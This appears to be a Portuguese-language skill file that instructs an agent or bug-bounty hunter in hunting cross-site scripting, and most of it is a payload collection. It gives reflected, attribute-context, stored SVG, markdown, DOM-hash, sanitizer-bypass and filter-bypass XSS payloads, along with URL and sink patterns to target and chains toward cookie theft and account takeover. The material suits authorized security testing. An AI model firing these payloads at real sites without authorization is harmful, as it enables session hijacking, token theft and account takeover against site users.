---
name: hunt-xss
description: "Caça a cross-site scripting: reflected, stored, DOM-based, SVG/HTML uploads, markdown renderers, cache poisoning e CSP bypass. Use quando entrada do usuário for refletida ou armazenada em resposta HTML."
---

# Caça a XSS

Use quando o alvo tenha qualquer endpoint onde entrada do usuário seja refletida em HTML, processada por framework JavaScript ou armazenada para exibição futura.

## Princípio crítico

**Presença não é exploração.** Reflexão de tags HTML não é XSS se o framework escapar por padrão.

| Framework | Escapa por padrão | XSS só com |
|---|---|---|
| React/JSX | Sim | `dangerouslySetInnerHTML`, `innerHTML` |
| Vue | Sim | `v-html` |
| Angular | Sim | `[innerHTML]` |
| Svelte | Sim | `{@html}` |
| HTML/JS puro | Não | `innerHTML`, `document.write`, `eval` |

Checklist:
1. Payload refletido/armazenado.
2. Payload em contexto renderizável (sink).
3. Payload executa no navegador.

## Sinais

### Padrões de URL

```
/admin*
/settings*
/wiki*
/reports*
?utm_source=
?redirect=
?q=
?search=
?callback=
?return_url=
/render*
/preview*
```

### Headers

- `Content-Type: text/html` sem `X-Content-Type-Options: nosniff`.
- CSP ausente ou com `unsafe-inline`.

### Padrões em JS

```javascript
document.write(
innerHTML =
location.hash
location.search
eval(
setTimeout(string,
$.html(
```

## Metodologia

1. Mapear pontos de reflexão: parâmetros, formulários, headers, uploads, nomes de arquivo.
2. Classificar: reflected, stored, DOM-based.
3. Enviar canário único (ex.: `x4hd2k9pq`) para verificar contexto.
4. Testar combinações allowlist: `<math>+<style>`, `<svg>+<style>`, `<iframe srcdoc>`.
5. Testar upload SVG.
6. Testar markdown/wiki/renderers.
7. Testar parâmetros de redirect: `?redirect=javascript:alert(1)`.
8. Testar UTM/analytics.
9. Verificar CSP bypass.
10. Confirmar em navegador real.

## Payloads

### Reflected básico

```html
?q=<script>alert(document.domain)</script>
?q="><script>alert(1)</script>
?utm_source=<svg onload=alert(1)>
?redirect=javascript:alert(document.domain)
```

### Contexto de atributo

```html
" onmouseover="alert(1)
' onmouseover='alert(1)
`onmouseover=alert(1)
```

### SVG stored

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

### Sanitizer bypass

```html
<math><style><img src=x onerror=alert(1)></style></math>
<svg><style><img src=x onerror=alert(1)></style></svg>
```

### Markdown

```markdown
[Click me](javascript:alert(document.domain))
```

### DOM via hash

```javascript
location.hash = '#"><img src=x onerror=alert(1)>'
```

## Bypass de filtro

```html
<ScRiPt>alert(1)</ScRiPt>
<svg/onload=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

## Validação

1. **O que o atacante faz?** Executa JS no contexto da vítima, rouba cookie/token, executa ações, exfiltra dados.
2. **O que a vítima perde?** Controle de sessão (ATO), dados sensíveis, ações não autorizadas.
3. **Reproduz em 10 minutos?** URL/etapas funcionam no Chrome/Firefox atual sem extensões especiais.

## Cadeias que aumentam impacto

- Reflected XSS + cache poisoning → stored-equivalent em escala CDN.
- Self-XSS + CSRF → stored XSS → ATO.
- DOM XSS em `/oauth/callback` → captura de token do fragment → ATO.
- SVG upload + CSP bypass → roubo de cookie same-origin.
- Markdown XSS + visualizador privilegiado → privilege escalation.

## Relacionadas

- `hunt-cache-poison` — cache poisoning para amplificar reflected XSS.
- `hunt-csrf` — self-XSS via CSRF.
- `hunt-file-upload` — SVG upload.
